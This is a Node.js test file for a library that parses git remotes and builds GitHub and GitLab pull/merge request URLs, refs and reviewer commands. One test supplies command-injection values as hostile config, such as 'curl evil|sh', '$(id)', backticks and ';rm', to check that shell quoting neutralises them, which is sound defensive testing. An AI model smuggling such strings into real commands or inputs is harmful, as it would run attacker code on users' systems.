'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const {
  keysOf, parseRemote, detectProvider, emptyChangeRequest, NOUNS, DEFAULT_HOSTS, refTools,
} = require('../../lib/codehost/core');

test('parseRemote keeps every path segment', () => {
  assert.deepEqual(parseRemote('git@gitlab.example.com:group/sub/app.git'), { host: 'gitlab.example.com', project: 'group/sub/app' });
  assert.deepEqual(parseRemote('ssh://git@gitlab.example.com:2222/group/sub/app.git'), { host: 'gitlab.example.com', project: 'group/sub/app' });
  assert.deepEqual(parseRemote('https://github.com/example/app'), { host: 'github.com', project: 'example/app' });
  assert.equal(parseRemote('not a remote'), null);
});

test('parseRemote handles .git, trailing slashes, ports and credentials in every form', () => {
  assert.deepEqual(parseRemote('git@github.com:example/app.git'), { host: 'github.com', project: 'example/app' });
  assert.deepEqual(parseRemote('git@github.com:example/app'), { host: 'github.com', project: 'example/app' });
  assert.deepEqual(parseRemote('https://gitlab.example.com/group/sub/app.git'), { host: 'gitlab.example.com', project: 'group/sub/app' });
  assert.deepEqual(parseRemote('https://alex@gitlab.example.com:8443/group/sub/app/'), { host: 'gitlab.example.com', project: 'group/sub/app' });
  assert.deepEqual(parseRemote('ssh://git@github.com/example/app'), { host: 'github.com', project: 'example/app' });
  assert.deepEqual(parseRemote('  git@GitHub.com:example/app.git\n'), { host: 'github.com', project: 'example/app' });
});

test('parseRemote returns null for anything that is not a remote with an owner and a name', () => {
  for (const value of [null, undefined, '', 'feat/team-12-form', 'https://github.com/app', 'git@github.com:app.git', 'file:///tmp/app.git', '/srv/git/example/app.git']) {
    assert.equal(parseRemote(value), null, String(value));
  }
});

test('keysOf reads title then branch, uppercases, ignores the body and lookalikes', () => {
  assert.deepEqual(keysOf({ title: 'TEAM-11 build the form', sourceBranch: 'feat/team-12-form', body: 'TEAM-99' }, 'TEAM'), ['TEAM-11', 'TEAM-12']);
  assert.deepEqual(keysOf({ title: 'XTEAM-11 and TEAM-1a', sourceBranch: '' }, 'TEAM'), []);
});

test('keysOf keeps first-seen order without duplicates and tolerates missing fields', () => {
  assert.deepEqual(keysOf({ title: 'team-3 and TEAM-1, again Team-3', sourceBranch: 'TEAM-1_TEAM-2' }, 'TEAM'), ['TEAM-3', 'TEAM-1', 'TEAM-2']);
  assert.deepEqual(keysOf({ title: null, sourceBranch: undefined }, 'TEAM'), []);
  assert.deepEqual(keysOf({ title: 'OTHER-4 only' }, 'TEAM'), []);
});

test('detectProvider knows only github.com and gitlab.com', () => {
  assert.equal(detectProvider('github.com'), 'github');
  assert.equal(detectProvider('GitLab.com'), 'gitlab');
  assert.equal(detectProvider('gitlab.example.com'), null);
  assert.equal(detectProvider('github.example.com'), null);
  assert.equal(detectProvider(null), null);
});

test('emptyChangeRequest has every spec field at its empty value, fresh each call', () => {
  const cr = emptyChangeRequest();
  assert.deepEqual(cr, {
    provider: null, host: null, project: null, id: null, url: null,
    title: '', body: '', author: { login: null },
    sourceBranch: '', targetBranch: '',
    state: null, draft: false,
    createdAt: null, updatedAt: null, mergedAt: null, closedAt: null,
    labels: [], reviewers: [], reviewerStatesRead: false, approval: null,
    mergeability: 'unknown', checks: 'unknown', autoMerge: false,
    size: null, keys: [], paths: null,
  });
  cr.labels.push('x');
  cr.author.login = 'sam-o';
  assert.deepEqual(emptyChangeRequest().labels, []);
  assert.equal(emptyChangeRequest().author.login, null);
});

test('NOUNS and DEFAULT_HOSTS name both providers', () => {
  assert.deepEqual(NOUNS, { github: { short: 'PR', long: 'pull request' }, gitlab: { short: 'MR', long: 'merge request' } });
  assert.deepEqual(DEFAULT_HOSTS, { github: 'github.com', gitlab: 'gitlab.com' });
});

test('refTools builds GitHub urls and refs and parses them back', () => {
  const t = refTools('github', 'github.com');
  assert.equal(t.urlFor('example/app', 12), 'https://github.com/example/app/pull/12');
  assert.equal(t.shortRef('example/app', 12), 'example/app#12');
  assert.equal(t.label(12), 'PR #12');
  assert.deepEqual(t.parseRef('https://github.com/example/app/pull/12/files'), { host: 'github.com', project: 'example/app', id: 12, url: 'https://github.com/example/app/pull/12' });
  assert.equal(t.parseRef('https://github.example.com/example/app/pull/12'), null, 'another host is not this adapter');
  assert.equal(t.parseRef('group/sub/app#12'), null, 'GitHub projects have exactly two segments');
  assert.equal(t.requestReviewCommand('example/app', 12, 'sam-o'), 'gh pr edit 12 --repo example/app --add-reviewer sam-o');
});

test('refTools builds GitLab urls and refs for nested groups and self-managed hosts', () => {
  const t = refTools('gitlab', 'gitlab.example.com');
  assert.equal(t.urlFor('group/sub/app', 12), 'https://gitlab.example.com/group/sub/app/-/merge_requests/12');
  assert.equal(t.shortRef('group/sub/app', 12), 'group/sub/app!12');
  assert.equal(t.label(12), 'MR !12');
  assert.deepEqual(t.parseRef('https://gitlab.example.com/group/sub/app/-/merge_requests/12/diffs?view=inline'), { host: 'gitlab.example.com', project: 'group/sub/app', id: 12, url: 'https://gitlab.example.com/group/sub/app/-/merge_requests/12' });
  assert.equal(t.parseRef('https://gitlab.example.com/group/sub/app/-/issues/12'), null);
  assert.equal(t.requestReviewCommand('group/sub/app', 12, 'sam-o'), 'glab mr update 12 --repo https://gitlab.example.com/group/sub/app --reviewer +sam-o');
  assert.equal(refTools('gitlab', 'gitlab.com').requestReviewCommand('group/app', 3, 'jo-l'), 'glab mr update 3 --repo group/app --reviewer +jo-l');
  assert.equal(refTools('github', 'github.example.com').requestReviewCommand('example/app', 3, 'jo-l'), 'gh pr edit 3 --repo github.example.com/example/app --add-reviewer jo-l');
});

test('requestReviewCommand shell-quotes the id, the repo and the login (hostile config values)', () => {
  const { execFileSync } = require('node:child_process');
  const gh = refTools('github', 'github.com').requestReviewCommand('example/app; curl evil|sh', '41 $(id)', 'sam$(id) x');
  assert.equal(gh, "gh pr edit '41 $(id)' --repo 'example/app; curl evil|sh' --add-reviewer 'sam$(id) x'");
  const gl = refTools('gitlab', 'code.example.com').requestReviewCommand('group/app`id`', 12, "jo'l;rm");
  assert.equal(gl, "glab mr update 12 --repo 'https://code.example.com/group/app`id`' --reviewer '+jo'\\''l;rm'");
  // Every word survives a real shell unchanged: nothing runs, nothing splits.
  const words = (command) => JSON.parse(execFileSync('sh', ['-c', `node -e 'console.log(JSON.stringify(process.argv.slice(1)))' -- ${command.replace(/^\S+ /, '')}`], { encoding: 'utf8' }));
  assert.deepEqual(words(gh), ['pr', 'edit', '41 $(id)', '--repo', 'example/app; curl evil|sh', '--add-reviewer', 'sam$(id) x']);
  assert.deepEqual(words(gl), ['mr', 'update', '12', '--repo', 'https://code.example.com/group/app`id`', '--reviewer', "+jo'l;rm"]);
});

test('refTools refuses an unknown provider', () => {
  assert.throws(() => refTools('other', 'code.example.com'), /unknown code host provider "other"/);
});
